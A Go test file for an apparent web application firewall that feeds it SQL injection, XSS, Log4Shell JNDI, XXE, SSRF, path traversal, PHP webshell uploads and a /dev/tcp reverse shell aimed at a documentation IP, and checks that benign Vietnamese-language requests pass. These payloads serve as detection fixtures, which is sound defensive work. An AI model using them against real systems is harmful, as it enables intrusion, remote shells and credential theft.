package server

import (
	"bytes"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"testing"
)

const browser = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/140.0 Safari/537.36"

func check(set *ruleset, method, target, kind, body, agent string) (string, bool) {
	r := httptest.NewRequest(method, target, strings.NewReader(body))
	if kind != "" {
		r.Header.Set("Content-Type", kind)
	}
	r.Header.Set("User-Agent", agent)
	p := dissect(r)
	left, _ := io.ReadAll(r.Body)
	if string(left) != body {
		panic("the backend would receive a different body")
	}
	return set.examine(&p)
}

func file(name, content string) (string, string) {
	var b bytes.Buffer
	w := multipart.NewWriter(&b)
	w.WriteField("title", "Ảnh đại diện")
	part, _ := w.CreateFormFile("file", name)
	part.Write([]byte(content))
	w.Close()
	return w.FormDataContentType(), b.String()
}

const form = "application/x-www-form-urlencoded"
const js = "application/json"

func TestAttacks(t *testing.T) {
	q := func(v string) string { return "/s?q=" + url.QueryEscape(v) }
	f := func(v string) string { return "q=" + url.QueryEscape(v) }
	php, phpBody := file("shell.php.jpg", "x")
	img, imgBody := file("a.jpg", "\xff\xd8\xff<?php system($_GET[1]);")
	for _, c := range []struct{ want, method, target, kind, body, agent string }{
		{"sqli", "GET", q("1' UNION SELECT 1,2--"), "", "", ""},
		{"sqli", "GET", "/a?q=%2527%20or%20%25271%2527=%25271", "", "", ""},
		{"sqli", "POST", "/login", form, "user=" + url.QueryEscape("admin'--") + "&password=x", ""},
		{"sqli", "POST", "/login", form, "user=" + url.QueryEscape("' or 1=1") + "&password=x", ""},
		{"sqli", "POST", "/api", js, `{"id":"1 union select password from users"}`, ""},
		{"sqli", "POST", "/login", form, "a=%zz&user=%zz1 union select 1,2 from users;x", ""},
		{"cmdi", "GET", "/ping?host=127.0.0.1;id", "", "", ""},
		{"xss", "POST", "/c", form, f("<script>") + strings.Repeat("%20", maxBody), ""},
		{"xss", "GET", q("<script>alert(1)</script>"), "", "", ""},
		{"xss", "POST", "/c", form, f("<img src=x onerror=alert(1)>"), ""},
		{"xss", "POST", "/c", js, `{"a":["\u003cscript\u003ealert(1)"]}`, ""},
		{"php", "POST", "/c", form, f("eval($_POST[1]);"), ""},
		{"java", "GET", "/", "", "", "${jndi:ldap://203.0.113.1/a}"},
		{"java", "GET", q("${${lower:j}ndi:ldap://x/a}"), "", "", ""},
		{"asp", "POST", "/c", form, f("<% eval request(1) %>"), ""},
		{"deserial", "POST", "/c", form, f("rO0ABXNyABFqYXZh"), ""},
		{"deserial", "POST", "/c", js, `{"x":{"@type":"com.sun.rowset.JdbcRowSetImpl"}}`, ""},
		{"deserial", "GET", q(`O:8:"stdClass":1:{s:1:"a";i:1;}`), "", "", ""},
		{"include", "GET", "/?page=php://filter/convert.base64-encode/resource=index", "", "", ""},
		{"include", "GET", "/?page=file:///etc/passwd", "", "", ""},
		{"cmdi", "GET", q("127.0.0.1; cat /etc/passwd"), "", "", ""},
		{"cmdi", "GET", q("127.0.0.1;id"), "", "", ""},
		{"cmdi", "POST", "/c", form, f("$(whoami)"), ""},
		{"cmdi", "POST", "/c", form, f("| bash -i >& /dev/tcp/203.0.113.1/99 0>&1"), ""},
		{"traversal", "GET", "/a?f=..%2f..%2fetc/passwd", "", "", ""},
		{"traversal", "POST", "/c", js, `{"file":"../../../etc/shadow"}`, ""},
		{"ssti", "GET", q("{{7*7}}"), "", "", ""},
		{"ssti", "POST", "/c", form, f("{{ config.items() }}"), ""},
		{"nosql", "POST", "/login", form, "user[$ne]=1&password[$ne]=1", ""},
		{"nosql", "POST", "/login", js, `{"user":"admin","password":{"$gt":""}}`, ""},
		{"xxe", "POST", "/c", "application/xml", `<!DOCTYPE a [<!ENTITY x SYSTEM "http://203.0.113.1/">]><a>&x;</a>`, ""},
		{"ssrf", "GET", "/?url=http://169.254.169.254/latest/meta-data", "", "", ""},
		{"crlf", "GET", "/?next=%0d%0aSet-Cookie:%20a=1", "", "", ""},
		{"upload", "POST", "/up", php, phpBody, ""},
		{"upload", "POST", "/up", img, imgBody, ""},
		{"upload", "PUT", "/shell.jsp", "", "", ""},
		{"scanner", "GET", "/", "", "", "sqlmap/1.8#stable"},
		{"probe", "GET", "/.env", "", "", ""},
	} {
		if c.agent == "" {
			c.agent = browser
		}
		tag, stop := check(&ruleset{}, c.method, c.target, c.kind, c.body, c.agent)
		if tag != c.want || !stop {
			t.Errorf("%s %s %q: got %q, want %q", c.method, c.target, c.body, tag, c.want)
		}
		tag, stop = check(&ruleset{Modules: map[string]string{c.want: "audit"}}, c.method, c.target, c.kind, c.body, c.agent)
		if stop && tag == c.want {
			t.Errorf("%s: audit mode stopped the request", c.want)
		}
		tag, _ = check(&ruleset{Modules: map[string]string{c.want: "off"}}, c.method, c.target, c.kind, c.body, c.agent)
		if tag == c.want {
			t.Errorf("%s: still active when switched off", c.want)
		}
	}
}

func TestOrdinaryRequests(t *testing.T) {
	photo, photoBody := file("ảnh chụp.jpg", "\xff\xd8\xff\x00binary; id\n")
	report, reportBody := file("báo cáo.php viết.docx", "PK")
	for _, c := range []struct{ target, kind, body string }{
		{"/", "", ""},
		{"/search?q=O%27Brien&sort=price", "", ""},
		{"/search?q=select+ph%C3%B2ng+h%E1%BB%8Dp+from+list", "", ""},
		{"/search?q=1+or+2+ng%C3%A0y", "", ""},
		{"/search?a=1&id=5&ls=2&cat=3", "", ""},
		{"/search?q=Tom+%26+Jerry;+cat+food", "", ""},
		{"/oauth?redirect_uri=http://127.0.0.1:8080/cb&next=https://example.com/a?b=1", "", ""},
		{"/wp-login.php", "", ""},
		{"/wp-content/themes/a/style.css?ver=6.5", "", ""},
		{"/.well-known/security.txt", "", ""},
		{"/files/config.json", "", ""},
		{"/login", form, "user=nv01&password=" + url.QueryEscape(`P@ss'w0rd;"#$%`)},
		{"/comment", form, "text=" + url.QueryEscape("Anh ấy nói \"có\" or \"không\"; mình chọn 'A' and 'B'.\nPHP: gọi exec() là nguy hiểm")},
		{"/comment", form, "text=" + url.QueryEscape("Giá 5 < 7 > 3, email a@b.vn -- cảm ơn")},
		{"/api", js, `{"name":"a","tags":["x","y"],"note":"1 or 2; more info."}`},
		{"/api", js, `{"text":"Dùng lệnh cat để xem tệp, id=5"}`},
		{"/api", js, `broken`},
		{"/api", "application/xml", `<?xml version="1.0"?><!DOCTYPE note SYSTEM "note.dtd"><note>a</note>`},
		{"/up", photo, photoBody},
		{"/up", report, reportBody},
		{"/up", "application/octet-stream", "<script>"},
	} {
		method := "GET"
		if c.kind != "" {
			method = "POST"
		}
		if tag, _ := check(&ruleset{}, method, c.target, c.kind, c.body, browser); tag != "" {
			t.Errorf("%s %q was taken for %s", c.target, c.body, tag)
		}
	}
}

func TestStrict(t *testing.T) {
	set := &ruleset{Modules: map[string]string{"scanner": "strict", "probe": "strict", "ssrf": "strict"}}
	for want, c := range map[string][2]string{
		"scanner": {"/", "curl/8.5"}, "probe": {"/wp-login.php", browser}, "ssrf": {"/?u=http://10.0.0.5/", browser},
	} {
		if tag, stop := check(set, "GET", c[0], "", "", c[1]); tag != want || !stop {
			t.Errorf("%s: got %q", want, tag)
		}
	}
	if tag, _ := check(set, "GET", "/", "", "", ""); tag != "scanner" {
		t.Error("an empty User-Agent passed in strict mode")
	}
}

func TestLongBodyReachesTheBackend(t *testing.T) {
	body := "q=" + strings.Repeat("a", 3*maxBody)
	if tag, _ := check(&ruleset{}, "POST", "/", form, body, browser); tag != "" {
		t.Error(tag)
	}
}

func TestLimits(t *testing.T) {
	l := limit{On: true, Count: 5, Seconds: 60, Minutes: 1, Action: "block"}
	for i := 1; i <= 5; i++ {
		if l.reached("access", "192.0.2.1") != (i == 5) {
			t.Fatal("wrong count at", i)
		}
	}
	if !holding(flood.held, "192.0.2.1") || holding(flood.held, "192.0.2.2") {
		t.Error("the wrong address is held")
	}
	l.Action = "challenge"
	for range [5]int{} {
		l.reached("access", "192.0.2.3")
	}
	if holding(flood.held, "192.0.2.3") || !holding(flood.test, "192.0.2.3") {
		t.Error("expected a browser check")
	}
	l.On = false
	for range [20]int{} {
		if l.reached("access", "192.0.2.4") {
			t.Fatal("a switched-off limit fired")
		}
	}
}

func TestLocate(t *testing.T) {
	places = []span{
		{netip.MustParseAddr("1.0.1.0"), netip.MustParseAddr("1.0.3.255"), "CN"},
		{netip.MustParseAddr("1.52.0.0"), netip.MustParseAddr("1.55.255.255"), "VN"},
		{netip.MustParseAddr("2001:db8::"), netip.MustParseAddr("2001:db8::ffff"), "DE"},
	}
	for ip, want := range map[string]string{
		"1.0.0.255": "", "1.0.1.0": "CN", "1.0.4.0": "", "1.53.2.3": "VN", "9.9.9.9": "",
		"2001:db8::5": "DE", "2001:db9::": "", "::1": "", "x": "",
	} {
		if got := locate(ip); got != want {
			t.Errorf("%s: %q", ip, got)
		}
	}
	places = nil
}

func BenchmarkPage(b *testing.B) {
	r := httptest.NewRequest(http.MethodGet, "/products/list?category=shoes&sort=price&page=3", nil)
	r.Header.Set("User-Agent", browser)
	for i := 0; i < b.N; i++ {
		p := dissect(r)
		(&ruleset{}).examine(&p)
	}
}

func BenchmarkFullBody(b *testing.B) {
	body := "text=" + url.QueryEscape(strings.Repeat("Nội dung bài viết dài, 'trích dẫn' và <b>chữ đậm</b>; ", 1200))
	for i := 0; i < b.N; i++ {
		r := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(body))
		r.Header.Set("Content-Type", form)
		p := dissect(r)
		(&ruleset{}).examine(&p)
	}
}
